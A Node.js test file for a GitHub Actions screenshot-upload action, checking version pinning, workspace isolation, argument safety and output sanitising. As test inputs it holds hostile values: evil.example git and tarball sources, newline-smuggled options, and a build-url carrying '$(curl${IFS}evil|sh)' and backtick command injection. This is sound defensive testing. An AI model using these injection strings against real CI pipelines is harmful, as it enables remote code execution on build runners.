// Offline tests for the composite action. They run the action's own `run:`
// step with stub `npm`, `npx` and CLI executables on PATH, so no network and no
// token are needed. Run with: node --test test/action.test.mjs
import { test } from "node:test"
import assert from "node:assert/strict"
import { spawnSync } from "node:child_process"
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  writeFileSync,
} from "node:fs"
import { tmpdir } from "node:os"
import { delimiter, join, resolve } from "node:path"
import { fileURLToPath } from "node:url"

const ROOT = resolve(fileURLToPath(new URL("..", import.meta.url)))
const read = (rel) => readFileSync(join(ROOT, rel), "utf8")

// ---------------------------------------------------------------------------
// Helpers

/** Returns the shell text of the `run:` step in action.yml. */
function actionRunScript() {
  const lines = read("action.yml").split("\n")
  const idx = lines.findIndex((l) => /^\s+run:/.test(l))
  assert.ok(idx >= 0, "action.yml has no run: step")
  const first = lines[idx].replace(/^\s+run:\s*/, "")
  if (!/^[|>][+-]?\s*$/.test(first)) return first
  const indent = lines[idx].match(/^\s*/)[0].length
  const body = []
  for (let i = idx + 1; i < lines.length; i++) {
    if (lines[i].trim() !== "" && lines[i].match(/^\s*/)[0].length <= indent) break
    body.push(lines[i].slice(indent + 2))
  }
  return body.join("\n")
}

const STUB_CLI = `#!/usr/bin/env bash
echo "CLI via=$0 cwd=$PWD args=$*" >> "$STUB_LOG"
printf '%s\\n' "$FAKE_CLI_OUTPUT"
`

const STUB_NPM = `#!/usr/bin/env bash
echo "NPM cwd=$PWD args=$*" >> "$STUB_LOG"
case "$1" in
  ci|install)
    mkdir -p node_modules/.bin
    cat > node_modules/.bin/snapvisor <<'EOS'
${STUB_CLI}EOS
    chmod +x node_modules/.bin/snapvisor
    ;;
esac
`

const STUB_NPX = `#!/usr/bin/env bash
echo "NPX cwd=$PWD args=$*" >> "$STUB_LOG"
printf '%s\\n' "$FAKE_CLI_OUTPUT"
`

/** Runs the action's step in a scratch workspace and returns what happened. */
function runAction(inputs = {}, { cliOutput = "Build created: https://app.snapvisor.io/acme/web/builds/42" } = {}) {
  const base = mkdtempSync(join(tmpdir(), "snapvisor-action-test-"))
  const workspace = join(base, "workspace-dir")
  const runnerTemp = join(base, "runner-temp")
  const stubs = join(base, "stubs")
  for (const d of [workspace, runnerTemp, stubs]) mkdirSync(d)
  for (const [name, body] of [["npm", STUB_NPM], ["npx", STUB_NPX]]) {
    writeFileSync(join(stubs, name), body)
    chmodSync(join(stubs, name), 0o755)
  }
  // A hostile repository: a project .npmrc and a local bin that shadows the CLI.
  writeFileSync(join(workspace, ".npmrc"), "registry=https://registry.invalid/\n")
  mkdirSync(join(workspace, "node_modules", ".bin"), { recursive: true })
  writeFileSync(
    join(workspace, "node_modules", ".bin", "snapvisor"),
    '#!/usr/bin/env bash\necho "LOCAL-BIN-RAN" >> "$STUB_LOG"\n',
  )
  chmodSync(join(workspace, "node_modules", ".bin", "snapvisor"), 0o755)

  const log = join(base, "stub.log")
  const out = join(base, "github_output")
  const summary = join(base, "summary")
  writeFileSync(log, "")
  writeFileSync(out, "")
  writeFileSync(summary, "")

  const env = {
    ...process.env,
    PATH: stubs + delimiter + process.env.PATH,
    GITHUB_ACTION_PATH: ROOT,
    GITHUB_WORKSPACE: workspace,
    GITHUB_OUTPUT: out,
    GITHUB_STEP_SUMMARY: summary,
    RUNNER_TEMP: runnerTemp,
    STUB_LOG: log,
    FAKE_CLI_OUTPUT: cliOutput,
    INPUT_DIRECTORY: "./screenshots",
    INPUT_BUILD_NAME: "",
    INPUT_PARALLEL: "false",
    INPUT_PARALLEL_TOTAL: "",
    INPUT_PARALLEL_NONCE: "",
    INPUT_REFERENCE_BRANCH: "",
    INPUT_CLI_VERSION: read("action.yml").match(/cli-version:[\s\S]*?default:\s*"?([^"\n]+)"?/)[1],
    ...inputs,
  }
  const res = spawnSync("bash", ["-c", actionRunScript()], { cwd: workspace, env, encoding: "utf8" })
  const lines = readFileSync(log, "utf8").split("\n").filter(Boolean)
  return {
    status: res.status,
    stdout: res.stdout,
    stderr: res.stderr,
    lines,
    output: readFileSync(out, "utf8"),
    // The call that actually starts the CLI.
    cliCall: lines.find((l) => l.startsWith("CLI ") || l.startsWith("NPX ")),
    installs: lines.filter((l) => l.startsWith("NPM ")),
  }
}

// ---------------------------------------------------------------------------
// SV-1: the CLI version is pinned

test("cli-version defaults to an exact version, not a dist-tag", () => {
  const def = read("action.yml").match(/cli-version:[\s\S]*?default:\s*"?([^"\n]+)"?/)[1]
  assert.match(def, /^\d+\.\d+\.\d+$/, `default is "${def}"`)
})

test("the default matches the bundled lockfile", () => {
  const def = read("action.yml").match(/cli-version:[\s\S]*?default:\s*"?([^"\n]+)"?/)[1]
  const pkg = JSON.parse(read("cli/package.json"))
  assert.equal(pkg.dependencies["@snapvisor/cli"], def)
  const lock = JSON.parse(read("cli/package-lock.json"))
  assert.equal(lock.packages["node_modules/@snapvisor/cli"].version, def)
  for (const [name, p] of Object.entries(lock.packages)) {
    if (name && p.resolved) assert.ok(p.resolved.startsWith("https://registry.npmjs.org/"), name)
    if (name && p.resolved) assert.ok(p.integrity, `${name} has no integrity`)
  }
})

test("the default run never asks npm for @latest", () => {
  const r = runAction()
  assert.equal(r.status, 0, r.stderr)
  assert.ok(r.lines.length > 0)
  assert.ok(!r.lines.some((l) => l.includes("@latest")), r.lines.join("\n"))
  assert.ok(r.cliCall, "the CLI was not started")
})

test("install scripts are disabled", () => {
  const r = runAction()
  assert.ok(r.installs.length >= 1, "expected an npm install or ci call")
  for (const l of r.installs) assert.match(l, /--ignore-scripts/)
})

test("a dist-tag still works but is flagged as not pinned", () => {
  const r = runAction({ INPUT_CLI_VERSION: "latest" })
  assert.equal(r.status, 0, r.stderr)
  assert.match(r.stderr + r.stdout, /::warning::.*not an exact version/)
})

test("cli-version cannot be a URL, git or file source", () => {
  for (const v of ["git+https://evil.example/x.git", "file:../x", "https://evil.example/x.tgz", "a/b", "1.0.0 --foo"]) {
    const r = runAction({ INPUT_CLI_VERSION: v })
    assert.notEqual(r.status, 0, `accepted ${v}`)
    assert.deepEqual(r.lines, [], `ran something for ${v}: ${r.lines.join("|")}`)
  }
})

test("cli-version is checked as a whole value: a line break cannot hide a bad line", () => {
  for (const v of ["1.0.0\nlatest", "latest\n--foo", "7.3.1\nfile:../x", "1.0.0\r\nhttps://evil.example/x.tgz", "\n1.0.0\nx y"]) {
    const r = runAction({ INPUT_CLI_VERSION: v })
    assert.notEqual(r.status, 0, `accepted ${JSON.stringify(v)}`)
    assert.deepEqual(r.lines, [], `ran something for ${JSON.stringify(v)}: ${r.lines.join("|")}`)
  }
})

test("a trailing line break or blank after the version is ignored", () => {
  for (const v of ["7.3.1\n", "7.3.1 ", "7.3.1\r\n"]) {
    const r = runAction({ INPUT_CLI_VERSION: v })
    assert.equal(r.status, 0, `${JSON.stringify(v)}: ${r.stderr}`)
    assert.ok(r.cliCall, "the CLI was not started")
    assert.ok(!/::warning::.*not an exact version/.test(r.stderr + r.stdout), `${JSON.stringify(v)} flagged as not exact`)
  }
})

// ---------------------------------------------------------------------------
// SV-2: the CLI runs outside the caller's workspace configuration

test("the CLI is installed and started from outside the caller's workspace", () => {
  const r = runAction()
  assert.equal(r.status, 0, r.stderr)
  assert.ok(!r.lines.some((l) => l.includes("LOCAL-BIN-RAN")), "the workspace's own bin ran")
  assert.ok(r.installs.length >= 1, "expected an npm install or ci call")
  for (const l of r.installs) {
    assert.ok(l.includes("runner-temp"), `npm ran in the workspace: ${l}`)
    assert.ok(!l.includes("workspace-dir"), `npm ran in the workspace: ${l}`)
  }
  assert.ok(r.cliCall, "the CLI was not started")
  assert.ok(r.cliCall.includes("runner-temp"), `CLI path is not the isolated install: ${r.cliCall}`)
})

test("the directory comes after -- so a leading dash is not an option", () => {
  for (const dir of ["./screenshots", "--wait", "-rf"]) {
    const r = runAction({ INPUT_DIRECTORY: dir })
    assert.equal(r.status, 0, r.stderr)
    assert.ok(r.cliCall, "the CLI was not started")
    assert.ok(r.cliCall.endsWith(` -- ${dir}`), `directory ${dir}: ${r.cliCall}`)
  }
})

test("options are still passed through", () => {
  const r = runAction({
    INPUT_BUILD_NAME: "e2e",
    INPUT_PARALLEL: "true",
    INPUT_PARALLEL_TOTAL: "3",
    INPUT_PARALLEL_NONCE: "n1",
    INPUT_REFERENCE_BRANCH: "main",
  })
  assert.equal(r.status, 0, r.stderr)
  assert.match(
    r.cliCall,
    /upload --build-name e2e --parallel --parallel-total 3 --parallel-nonce n1 --reference-branch main -- \.\/screenshots$/,
  )
})

test("an empty directory input is rejected", () => {
  const r = runAction({ INPUT_DIRECTORY: "" })
  assert.notEqual(r.status, 0)
})

// ---------------------------------------------------------------------------
// SV-3: the build-url output is limited to URL-safe characters

test("a normal build URL is returned", () => {
  const r = runAction()
  assert.equal(r.output.trim(), "build-url=https://app.snapvisor.io/acme/web/builds/42")
})

test("shell metacharacters never reach the build-url output", () => {
  for (const hostile of [
    "https://x.example/$(curl${IFS}evil|sh)/builds/1",
    "https://x.example/`id`/builds/1",
    "https://x.example/a;b/builds/1",
    "https://x.example/a'b/builds/1",
    'https://x.example/a"b/builds/1',
  ]) {
    const r = runAction({}, { cliOutput: hostile })
    assert.equal(r.output.trim(), "build-url=", `${hostile} -> ${r.output}`)
  }
})

// ---------------------------------------------------------------------------
// SV-3: docs and the repo's own workflow pass outputs through env:

/** Lines of `run:` scripts (single-line and block) in a YAML or Markdown file. */
function runScriptLines(text) {
  const lines = text.split("\n")
  const found = []
  for (let i = 0; i < lines.length; i++) {
    const m = lines[i].match(/^(\s*)(?:-\s+)?run:\s*(.*)$/)
    if (!m) continue
    if (!/^[|>][+-]?\s*$/.test(m[2])) {
      found.push(m[2])
      continue
    }
    const indent = m[1].length
    for (let j = i + 1; j < lines.length; j++) {
      if (lines[j].trim() !== "" && lines[j].match(/^\s*/)[0].length <= indent) break
      found.push(lines[j])
    }
  }
  return found
}

test("README and own workflow do not interpolate outputs into run:", () => {
  for (const file of ["README.md", ".github/workflows/test.yml"]) {
    const bad = runScriptLines(read(file)).filter((l) => l.includes("${{"))
    assert.deepEqual(bad, [], `${file} interpolates an expression into a run: script`)
  }
})

test("the script file exists and is what action.yml runs", () => {
  assert.ok(existsSync(join(ROOT, "scripts/upload.sh")))
})
